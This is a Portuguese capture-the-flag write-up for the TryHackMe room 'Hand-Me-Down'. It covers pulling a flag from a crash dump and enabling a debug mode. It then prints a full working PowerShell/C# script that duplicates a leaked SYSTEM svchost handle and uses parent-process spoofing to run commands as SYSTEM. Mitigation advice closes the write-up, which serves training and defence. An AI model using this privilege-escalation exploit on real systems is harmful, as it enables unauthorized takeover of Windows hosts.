# TryHackMe — SQ4: Hand-Me-Down

- **Difficulty:** Medium
- **Category:** Windows Reverse Engineering
- **Target:** `TBL-JUMP-01` (`10.144.180.138`)

## 1. Reconhecimento inicial

- Acesso inicial ao ambiente Windows como `testuser`.
- Identificação do serviço `TimberlineDHS` e do processo de bandeja `TimberlineHealthTray.exe`.

![Reconhecimento inicial](images/01-recon-inicial.png)

## 2. Flag 1 — Crash Dump

- Arquivo localizado em `C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp`.

![Estrutura em ProgramData](images/02-programdata-dump.png)

- Como o texto em UTF-16LE estava desalinhado em um byte ímpar dentro do dump (impedindo a busca simples), a leitura foi feita testando os offsets `0` e `1`:

```powershell
$p = "C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp"
$b = [System.IO.File]::ReadAllBytes($p)
foreach ($o in 0,1) {
    $s = [System.Text.Encoding]::Unicode.GetString($b, $o, $b.Length - $o)
    $m = [regex]::Matches($s, 'THM\{[^}\r\n]+\}')
    if ($m.Count -gt 0) { "OFFSET $o -> " + $m[0].Value }
}
```

![Flag 1 no crash dump](images/03-flag1-crashdump.png)


## 3. Ativação do modo debug

- Criação do arquivo `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`.
- O processo `TimberlineHealthTray.exe` reiniciou automaticamente com o argumento `/debug` (esse gatilho foi identificado na análise do comportamento do serviço/binário ao verificar a pasta `logs`).

![Ativação do modo debug](images/04-debug-mode.png)

## 4. Análise de handles

- Inspeção no System Informer mostrou o handle herdado do processo pai `svchost.exe` com `Full control`.

![Handle herdado - instância 1](images/05-handle-herdada-1.png)

- Em uma nova sessão (após reinício da máquina/serviço, por isso os PIDs mudaram de `4988`/`2240` para `4812`/`2316`), o handle `572` aponta para `svchost.exe` (PID `2316`). Como `svchost.exe` roda como `SYSTEM` e o handle tem `Full control`, um processo de baixo privilégio consegue reutilizá-lo para herdar esse contexto privilegiado:

![Handle herdado - instância 2](images/06-handle-herdada-2.png)

## 5. Script e resultado (Flag 2)

Resumo do que o `spoaf.ps1` faz (lembre-se de ajustar os PIDs `4812` e `2316`, pois eles mudam a cada sessão):

1. Enumera os handles abertos no sistema via `NtQuerySystemInformation(64)`.
2. Duplica o handle de `Full control` do `svchost.exe` herdado pelo `TimberlineHealthTray.exe` usando `DuplicateHandle`.
3. Cria um novo processo filho herdando o `svchost.exe` como processo pai (`PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`), executando comandos como `SYSTEM`.

<details>
<summary>Ver script completo (spoaf.ps1)</summary>

```powershell
$source = @'
using System;
using System.Text;
using System.Runtime.InteropServices;

public class Helper
{
    [StructLayout(LayoutKind.Sequential)]
    struct HANDLE_ENTRY
    {
        public IntPtr Object;
        public UIntPtr ProcessId;
        public UIntPtr HandleValue;
        public uint GrantedAccess;
        public ushort CreatorBackTraceIndex;
        public ushort ObjectTypeIndex;
        public uint HandleAttributes;
        public uint Reserved;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFO
    {
        public int cb;
        public IntPtr lpReserved, lpDesktop, lpTitle;
        public int dwX, dwY, dwXSize, dwYSize;
        public int dwXCountChars, dwYCountChars;
        public int dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2;
        public IntPtr hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct STARTUPINFOEX
    {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    struct PROCESS_INFORMATION
    {
        public IntPtr hProcess, hThread;
        public uint dwProcessId, dwThreadId;
    }

    [DllImport("ntdll.dll")]
    static extern int NtQuerySystemInformation(
        int cls, IntPtr buffer, int length, out int returned);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern IntPtr OpenProcess(
        uint access, bool inherit, uint pid);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool DuplicateHandle(
        IntPtr sourceProcess, IntPtr sourceHandle,
        IntPtr targetProcess, out IntPtr targetHandle,
        uint access, bool inherit, uint options);

    [DllImport("kernel32.dll")]
    static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern uint GetProcessId(IntPtr process);

    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool InitializeProcThreadAttributeList(
        IntPtr list, int count, int flags, ref IntPtr size);

    [DllImport("kernel32.dll", SetLastError = true)]
    static extern bool UpdateProcThreadAttribute(
        IntPtr list, uint flags, IntPtr attribute,
        IntPtr value, IntPtr size,
        IntPtr previous, IntPtr returned);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    static extern bool CreateProcessW(
        string application, StringBuilder command,
        IntPtr processAttributes, IntPtr threadAttributes,
        bool inheritHandles, uint flags,
        IntPtr environment, string directory,
        ref STARTUPINFOEX startup,
        out PROCESS_INFORMATION information);

    static Exception Error(string name)
    {
        return new Exception(name + ": " + Marshal.GetLastWin32Error());
    }

    public static void Run(uint trayPid, uint systemPid, string command)
    {
        if (IntPtr.Size != 8)
            throw new Exception("Use 64-bit PowerShell.");

        IntPtr tray = OpenProcess(0x40, false, trayPid);
        if (tray == IntPtr.Zero) throw Error("OpenProcess");

        IntPtr parent = IntPtr.Zero;
        IntPtr buffer = IntPtr.Zero;

        try
        {
            int size = 1024 * 1024;
            int status, returned;

            while (true)
            {
                buffer = Marshal.AllocHGlobal(size);
                status = NtQuerySystemInformation(64, buffer, size, out returned);

                if (status == 0) break;

                Marshal.FreeHGlobal(buffer);
                buffer = IntPtr.Zero;

                if (status != unchecked((int)0xC0000004))
                    throw new Exception("NtQuerySystemInformation: " + status.ToString("X"));

                size = Math.Max(size * 2, returned + 65536);
            }

            ulong count = unchecked((ulong)Marshal.ReadInt64(buffer));
            int offset = 16;
            int entrySize = Marshal.SizeOf(typeof(HANDLE_ENTRY));

            for (ulong i = 0; i < count; i++)
            {
                IntPtr location = IntPtr.Add(buffer, offset + (int)i * entrySize);
                HANDLE_ENTRY entry = (HANDLE_ENTRY)Marshal.PtrToStructure(location, typeof(HANDLE_ENTRY));

                if (entry.ProcessId.ToUInt64() != trayPid)
                    continue;

                IntPtr sourceHandle = new IntPtr(unchecked((long)entry.HandleValue.ToUInt64()));
                IntPtr duplicate;

                if (!DuplicateHandle(tray, sourceHandle, GetCurrentProcess(), out duplicate, 0, false, 2))
                    continue;

                if (GetProcessId(duplicate) == systemPid)
                {
                    parent = duplicate;
                    break;
                }

                CloseHandle(duplicate);
            }

            if (parent == IntPtr.Zero)
                throw new Exception("Leaked svchost handle not found.");

            IntPtr attrSize = IntPtr.Zero;
            InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref attrSize);

            IntPtr attributes = Marshal.AllocHGlobal(attrSize);
            IntPtr parentValue = Marshal.AllocHGlobal(IntPtr.Size);

            try
            {
                if (!InitializeProcThreadAttributeList(attributes, 1, 0, ref attrSize))
                    throw Error("InitializeProcThreadAttributeList");

                Marshal.WriteIntPtr(parentValue, parent);

                if (!UpdateProcThreadAttribute(attributes, 0, new IntPtr(0x00020000), parentValue, new IntPtr(IntPtr.Size), IntPtr.Zero, IntPtr.Zero))
                    throw Error("UpdateProcThreadAttribute");

                STARTUPINFOEX startup = new STARTUPINFOEX();
                startup.StartupInfo.cb = Marshal.SizeOf(typeof(STARTUPINFOEX));
                startup.lpAttributeList = attributes;

                PROCESS_INFORMATION info;

                if (!CreateProcessW(null, new StringBuilder(command), IntPtr.Zero, IntPtr.Zero, false, 0x00080010, IntPtr.Zero, null, ref startup, out info))
                    throw Error("CreateProcess");

                Console.WriteLine("Created process PID: " + info.dwProcessId);

                CloseHandle(info.hProcess);
                CloseHandle(info.hThread);
            }
            finally
            {
                Marshal.FreeHGlobal(parentValue);
                Marshal.FreeHGlobal(attributes);
            }
        }
        finally
        {
            if (parent != IntPtr.Zero) CloseHandle(parent);
            if (buffer != IntPtr.Zero) Marshal.FreeHGlobal(buffer);
            CloseHandle(tray);
        }
    }
}
'@
Add-Type -TypeDefinition $source

# 1. Confirmar escalada para SYSTEM
[Helper]::Run(
    4812,
    2316,
    'cmd.exe /c "whoami > C:\Users\testuser\proof.txt"'
)
Start-Sleep -Seconds 1
Get-Content C:\Users\testuser\proof.txt

# 2. Localizar arquivos de flag
[Helper]::Run(
    4812,
    2316,
    'cmd.exe /c "dir /s /b C:\*flag* > C:\Users\testuser\flag_files.txt 2>&1 & findstr /s /i /m \"THM{\" C:\Users\Administrator\*.* >> C:\Users\testuser\flag_files.txt 2>&1"'
)
Start-Sleep -Seconds 3
Get-Content C:\Users\testuser\flag_files.txt

# 3. Ler a root flag (ajuste o caminho conforme o resultado anterior)
[Helper]::Run(
    4812,
    2316,
    'cmd.exe /c "type C:\Users\Administrator\Desktop\flag.txt > C:\Users\testuser\root_flag.txt 2>&1"'
)
Start-Sleep -Seconds 2
Get-Content C:\Users\testuser\root_flag.txt
```

</details>


Abaixo, um trecho do script utilizado para validar a execução:

![Trecho do script](images/07-spoaf-script.png)

Por fim, a saída no PowerShell confirmando o arquivo encontrado e a leitura final (censurada para evitar spoiler):

![Resultado final e Flag 2](images/08-exploit-flag2.png)


## 6. Lições aprendidas e mitigação

- Evitar armazenar arquivos de crash dump com informações sensíveis em diretórios acessíveis a usuários comuns (`ProgramData`).
- Restringir permissões de escrita em diretórios usados para acionar modos de depuração.
- Evitar a herança de handles privilegiados por processos executados em contexto de baixo privilégio.

## Referências

- System Informer
- Sysinternals Handle
- Documentação Microsoft: `PROCESS_DUP_HANDLE`, `NtQuerySystemInformation`, `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS`
